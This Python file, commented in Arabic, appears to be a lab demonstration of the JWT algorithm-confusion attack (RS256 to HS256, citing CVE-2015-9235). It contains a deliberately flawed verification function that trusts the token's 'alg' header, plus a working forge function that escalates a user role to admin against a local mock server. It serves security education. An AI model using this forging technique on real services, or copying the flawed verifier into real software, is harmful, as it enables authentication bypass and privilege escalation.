"""
M2 - هجمة JWT Algorithm Confusion (RS256 to HS256)
تستغل كون المفتاح العام RS256 معروفًا، وتستخدمه كمفتاح HMAC سري
لتزوير توكن JWT موقّع بـHS256 يمرّ التحقق على سيرفر غير آمن
هذه ثغرة حقيقية (CVE-2015-9235 وأمثالها) أثرت على عدة مكتبات JWT شهيرة
"""

import sys
import os
import hmac
import hashlib
import base64
import json
import time

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from utils import get_logger

from cryptography.hazmat.primitives.asymmetric import rsa, padding as asym_padding
from cryptography.hazmat.primitives import serialization, hashes
from cryptography.exceptions import InvalidSignature

logger = get_logger("M2.jwt_confusion")


def b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def b64url_decode(data: str) -> bytes:
    padding = "=" * (4 - len(data) % 4)
    return base64.urlsafe_b64decode(data + padding)


class VulnerableJWTServer:
    """
    خادم JWT 'ضعيف': يتوقع RS256، لكن دالة التحقق لديه معيبة
    بحيث تستخدم نفس 'المفتاح' (public_key_pem) كمفتاح HMAC إذا ادّعى
    التوكن أنه موقّع بـHS256 - هذا هو جوهر ثغرة Algorithm Confusion
    """

    def __init__(self):
        self.private_key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
        self.public_key = self.private_key.public_key()
        self.public_key_pem = self.public_key.public_bytes(
            encoding=serialization.Encoding.PEM,
            format=serialization.PublicFormat.SubjectPublicKeyInfo,
        )

    def issue_legitimate_token(self, payload: dict) -> str:
        """يصدر توكن شرعي موقّع بـRS256 (المسار الصحيح المعتاد)"""
        header = {"alg": "RS256", "typ": "JWT"}
        header_b64 = b64url_encode(json.dumps(header).encode())
        payload_b64 = b64url_encode(json.dumps(payload).encode())
        signing_input = f"{header_b64}.{payload_b64}".encode()

        signature = self.private_key.sign(
            signing_input,
            asym_padding.PKCS1v15(),
            hashes.SHA256(),
        )
        sig_b64 = b64url_encode(signature)
        return f"{header_b64}.{payload_b64}.{sig_b64}"

    def verify_token_VULNERABLE(self, token: str) -> dict:
        """
        دالة التحقق المعيبة: تقرأ الخوارزمية من الـheader (الذي يتحكم به المرسل!)
        وتستخدم public_key_pem كمفتاح HMAC إذا كانت الخوارزمية HS256
        """
        try:
            header_b64, payload_b64, sig_b64 = token.split(".")
            header = json.loads(b64url_decode(header_b64))
            alg = header.get("alg")

            signing_input = f"{header_b64}.{payload_b64}".encode()
            provided_signature = b64url_decode(sig_b64)

            if alg == "HS256":
                expected_signature = hmac.new(
                    self.public_key_pem, signing_input, hashlib.sha256
                ).digest()
                valid = hmac.compare_digest(expected_signature, provided_signature)
            elif alg == "RS256":
                try:
                    self.public_key.verify(
                        provided_signature, signing_input,
                        asym_padding.PKCS1v15(), hashes.SHA256(),
                    )
                    valid = True
                except InvalidSignature:
                    valid = False
            else:
                valid = False

            payload = json.loads(b64url_decode(payload_b64)) if valid else None
            return {"valid": valid, "algorithm_used": alg, "payload": payload}

        except Exception as e:
            return {"valid": False, "error": str(e)}


def forge_confused_token(public_key_pem: bytes, forged_payload: dict) -> str:
    """يزوّر توكن JWT باستخدام المفتاح العام كمفتاح HMAC"""
    header = {"alg": "HS256", "typ": "JWT"}
    header_b64 = b64url_encode(json.dumps(header).encode())
    payload_b64 = b64url_encode(json.dumps(forged_payload).encode())
    signing_input = f"{header_b64}.{payload_b64}".encode()

    forged_signature = hmac.new(public_key_pem, signing_input, hashlib.sha256).digest()
    sig_b64 = b64url_encode(forged_signature)

    return f"{header_b64}.{payload_b64}.{sig_b64}"


def run_jwt_confusion_attack() -> dict:
    start = time.time()
    server = VulnerableJWTServer()

    legit_payload = {"user_id": 42, "role": "user"}
    legit_token = server.issue_legitimate_token(legit_payload)
    legit_result = server.verify_token_VULNERABLE(legit_token)

    forged_payload = {"user_id": 42, "role": "admin"}
    forged_token = forge_confused_token(server.public_key_pem, forged_payload)
    forged_result = server.verify_token_VULNERABLE(forged_token)

    elapsed = time.time() - start
    attack_succeeded = forged_result.get("valid") is True

    result = {
        "legit_token_valid": legit_result.get("valid"),
        "forged_token_valid": forged_result.get("valid"),
        "forged_payload_accepted": forged_result.get("payload"),
        "privilege_escalation_succeeded": attack_succeeded and forged_result.get("payload", {}).get("role") == "admin",
        "time_seconds": round(elapsed, 6),
    }

    if attack_succeeded:
        logger.warning("هجمة Algorithm Confusion نجحت! تم رفع الصلاحيات دون معرفة المفتاح الخاص")
    else:
        logger.info("هجمة Algorithm Confusion فشلت - الخادم محمي بشكل صحيح")

    return result


if __name__ == "__main__":
    print("=" * 70)
    print("هجمة JWT Algorithm Confusion (RS256 إلى HS256)")
    print("=" * 70)

    result = run_jwt_confusion_attack()

    print(f"\nالتوكن الشرعي (RS256) صالح؟ {result['legit_token_valid']}")
    print(f"هل التوكن المزوّر نجح بالتحقق؟ {result['forged_token_valid']}")
    print(f"هل تم رفع الصلاحيات فعليًا؟ {result['privilege_escalation_succeeded']}")
    print(f"الوقت: {result['time_seconds']} ثانية")
    print("=" * 70)
